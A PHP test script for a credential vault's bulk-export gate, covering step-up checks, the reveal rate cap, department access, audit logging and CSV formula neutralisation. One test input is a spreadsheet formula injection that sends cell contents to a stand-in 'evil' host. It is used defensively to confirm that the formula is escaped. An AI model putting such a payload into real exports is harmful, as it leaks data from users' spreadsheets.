<?php
declare(strict_types=1);
/* IR2/IR7/IR29: bulk credential export is gated once; a refusal is all-or-nothing (scratch DB: audit_events). */
require __DIR__ . '/dsF_lib.php';
$root = dirname(__DIR__);
require_once $root . '/includes/vault_reveal.php';
require_once $root . '/includes/vault_page_gate.php';
require_once $root . '/includes/vault_reveal_guard.php';
require_once $root . '/src/Reports/ReportExport.php';
$db = dsF_db();
$db->query('DELETE FROM audit_events');
$actor = ['id' => 7, 'name' => 'Pat', 'is_admin' => true, 'has_password' => true];
$creds = [];
for ($i = 1; $i <= 120; $i++) { $creds[] = ['id' => $i, 'client_id' => 1]; }
$now = 1_000_000;
$fresh = ['vault_stepup_at' => $now - 60];
$stale = ['vault_stepup_at' => $now - 3600];
$events = [];
$rec = function (string $s, array $m) use (&$events, $db): void { $events[] = [$s, $m]; $db->query("INSERT INTO audit_events SET event_type = 'vault.credential_revealed', actor_user_id = 7"); };

$r = vaultBulkExportGateCore($db, $fresh, $actor, $creds, 'credential_csv_export', 15, 30, $now, $rec);
dsF_ok($r['allowed'] === true, '120 credentials with a fresh step-up are allowed in one decision (old per-row guard stopped at 30)');
dsF_ok(count($events) === 1 && $events[0][1]['count'] === 120 && count($events[0][1]['credential_ids']) === 120, 'exactly one audit event, naming all 120 credentials');
dsF_ok(vaultRevealCount($db, 7) === 1, 'the export counts as ONE reveal against the cap, not 120');

$events = [];
$r = vaultBulkExportGateCore($db, $stale, $actor, $creds, 'credential_csv_export', 15, 30, $now, $rec);
dsF_ok($r['allowed'] === false && $r['reason'] === 'stepup' && $r['error'] !== '' && $events === [], 'lapsed step-up: whole export refused with a message, nothing recorded');

$db->query('DELETE FROM audit_events');
for ($i = 0; $i < 30; $i++) { $db->query("INSERT INTO audit_events SET event_type = 'vault.credential_revealed', actor_user_id = 7"); }
$r = vaultBulkExportGateCore($db, $fresh, $actor, $creds, 'credential_csv_export', 15, 30, $now, $rec);
dsF_ok($r['allowed'] === false && $r['reason'] === 'rate_limited' && $events === [], 'user already at the reveal cap: whole export refused, nothing recorded');

$db->query('DELETE FROM audit_events');
$r = vaultBulkExportGateCore($db, $fresh, $actor, [['id' => 1, 'client_id' => 1], ['id' => 2, 'client_id' => 9]], 'credential_csv_export', 15, 30, $now, $rec, fn (int $c): bool => $c === 1);
dsF_ok($r['allowed'] === false && $r['reason'] === 'access' && $events === [], 'one credential in a department the user cannot reach: whole export refused');

$sso = ['id' => 8, 'name' => 'Sam', 'is_admin' => false, 'has_password' => false];
$r = vaultBulkExportGateCore($db, $stale, $sso, [['id' => 1, 'client_id' => 0]], 'credential_csv_export', 15, 30, $now, $rec, fn (int $c): bool => true);
dsF_ok($r['allowed'] === true, 'SSO user (no local password) has no step-up to satisfy, same as the per-row guard');

// IR29: formula guard on Name / Description / URI; secrets raw
use ITFlow\Reports\ReportExport as RE;
dsF_ok(RE::cell('=HYPERLINK("https://evil/?"&D2,"x")') === "'=HYPERLINK(\"https://evil/?\"&D2,\"x\")", 'a formula name is neutralised');
$src = (string) file_get_contents($root . '/agent/post/credential.php');
$block = substr($src, (int) strpos($src, "export_credentials_csv"), 4000);
dsF_ok(!str_contains($block, "'[withheld]'") && str_contains($block, 'vaultBulkExportGate('), 'handler: gate called, no placeholder rows written');
dsF_ok(str_contains($block, 'ReportExport::cell($row[\'credential_name\'])') && !str_contains($block, 'ReportExport::cell($credential_password)'), 'handler: name guarded, password raw');
$cl = (string) file_get_contents($root . '/agent/post/client.php');
dsF_ok(str_contains($cl, "vaultBulkExportGate(\$mysqli, \$pdf_cred_rows, 'client_pdf_export')") && !str_contains($cl, "= '[withheld]'"), 'department PDF: gate called once, no placeholder');
$db->query('DELETE FROM audit_events');
dsF_done();
